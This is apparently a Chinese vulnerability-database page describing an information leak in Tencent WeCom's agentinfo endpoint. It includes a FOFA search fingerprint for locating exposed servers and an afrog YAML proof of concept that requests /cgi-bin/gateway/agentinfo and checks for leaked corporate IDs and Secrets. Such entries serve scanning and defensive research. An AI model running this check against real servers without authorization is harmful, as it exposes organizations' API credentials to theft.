---
title: 'tencent-wechat-agentinfo-disclosure: 腾讯 企业微信 agentinfo 信息泄漏漏洞'
cve: ''
severity: 高危
type: ''
vendor: 腾讯
product: Tencent WeChat
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tencent-wechat-agentinfo-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/sK5IF7qoI-8Dgjfq9tnKAoci-K5_LIfTVioqm061qtKAixWgeWNbu1R7cS2_41syybm1IvuYZv8kceO6Og6gmqytCnbTl1X9njerLtGjIh25G-1vNuqrK50RE6UqUEE0dtQkgA
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/others/%E8%85%BE%E8%AE%AF-%E4%BC%81%E4%B8%9A%E5%BE%AE%E4%BF%A1-agentinfo-%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/653391060
- http://www.gzwangan.com/?p=3435
- https://github.com/ibaiw/2023Hvv/blob/main/%E4%BC%81%E4%B8%9A%E5%BE%AE%E4%BF%A1%EF%BC%88%E7%A7%81%E6%9C%89%E5%8C%96%E7%89%88%E6%9C%AC%EF%BC%89%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/murphysec/article/details/132336142
- https://stack.chaitin.com/vuldb/detail/746ba950-8bcb-4c2e-9704-b2338332e8f9
- https://zhuanlan.zhihu.com/p/652422554
- https://www.cncso.com/enterprise-wechat-api-interface-unauthorized-vulnerabilities.html
- https://www.ddpoc.com/DVB-2023-4915.html
- https://x7peeps.com/%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0/%E4%BC%81%E4%B8%9A%E5%BE%AE%E4%BF%A1%E7%A7%81%E6%9C%89%E5%8C%96%E9%83%A8%E7%BD%B2api%E6%9C%AA%E6%8E%88%E6%9D%83%E6%BC%8F%E6%B4%9E/index.html
---

# tencent-wechat-agentinfo-disclosure: 腾讯 企业微信 agentinfo 信息泄漏漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sK5IF7qoI-8Dgjfq9tnKAoci-K5_LIfTVioqm061qtKAixWgeWNbu1R7cS2_41syybm1IvuYZv8kceO6Og6gmqytCnbTl1X9njerLtGjIh25G-1vNuqrK50RE6UqUEE0dtQkgA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Tencent WeChat
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

腾讯 企业微信 agentinfo 接口存在信息泄漏漏洞，攻击者通过漏洞可以获取企业微信 SecretFOFA: body="wework_admin.normal_layout"

## PoC

```yaml
id: tencent-wechat-agentinfo-disclosure

info:
  name: 腾讯 企业微信 agentinfo 信息泄漏漏洞
  author: peiqi
  severity: high
  verified: true
  description: |
    腾讯 企业微信 agentinfo 接口存在信息泄漏漏洞，攻击者通过漏洞可以获取企业微信 Secret
    FOFA: body="wework_admin.normal_layout"
  reference:
    - https://peiqi.wgpsec.org/wiki/webapp/腾讯/腾讯%20企业微信%20agentinfo%20信息泄漏漏洞.html
  tags: tencent,wechat,disclosure
  created: 2023/08/13

set:
  randstr: randomLowercase(12)
rules:
  r0:
    request:
      method: GET
      path: /cgi-bin/gateway/agentinfo
    expression: response.status == 200 && response.body.bcontains(b'"strcorpid":') && response.body.bcontains(b'"Secret":')
expression: r0()
```

独立文件：[`pocs/2025/2025_tencent-wechat-agentinfo-disclosure-腾讯-企业微信-agentinfo-信息泄漏漏洞.yaml`](../../pocs/2025/2025_tencent-wechat-agentinfo-disclosure-腾讯-企业微信-agentinfo-信息泄漏漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tencent-wechat-agentinfo-disclosure.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/others/%E8%85%BE%E8%AE%AF-%E4%BC%81%E4%B8%9A%E5%BE%AE%E4%BF%A1-agentinfo-%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/653391060
- http://www.gzwangan.com/?p=3435
- https://github.com/ibaiw/2023Hvv/blob/main/%E4%BC%81%E4%B8%9A%E5%BE%AE%E4%BF%A1%EF%BC%88%E7%A7%81%E6%9C%89%E5%8C%96%E7%89%88%E6%9C%AC%EF%BC%89%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/murphysec/article/details/132336142
- https://stack.chaitin.com/vuldb/detail/746ba950-8bcb-4c2e-9704-b2338332e8f9
- https://zhuanlan.zhihu.com/p/652422554
- https://www.cncso.com/enterprise-wechat-api-interface-unauthorized-vulnerabilities.html
- https://www.ddpoc.com/DVB-2023-4915.html
- https://x7peeps.com/%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0/%E4%BC%81%E4%B8%9A%E5%BE%AE%E4%BF%A1%E7%A7%81%E6%9C%89%E5%8C%96%E9%83%A8%E7%BD%B2api%E6%9C%AA%E6%8E%88%E6%9D%83%E6%BC%8F%E6%B4%9E/index.html
